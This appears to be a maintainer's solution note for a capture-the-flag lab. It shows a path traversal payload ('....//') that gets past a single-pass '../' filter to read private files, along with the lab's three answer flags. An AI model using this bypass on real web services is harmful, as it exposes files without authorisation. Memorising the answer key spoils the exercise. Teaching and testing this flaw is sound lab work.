# Maintainer notes

## Solution

Request `/note?name=....//....//srv/private/note`: one pass of the filter leaves `../../srv/private/note`. Repeat with `key`.

-   `service-docs`: `HACKIN{76512a239bd6c7654aa54ca6cb71d559}`
-   `private-note`: `HACKIN{59bc9f1ea2d91269d6b35b1fe7fa8198}`
-   `private-key`: `HACKIN{c1ae347456f0fdd3e037ca470c6fecc1}`

## Security note

The notes service removes ../ from the requested name once, so a name such as ....// still climbs out of the notes folder. The weakness is deliberate, in a made-up service of this lab, and it teaches the reasoning. The service has its own account and keeps its private files for itself. Names and flags are made up. The lab has no route outside, and no kernel or Docker weakness is used. The lab does not need root.
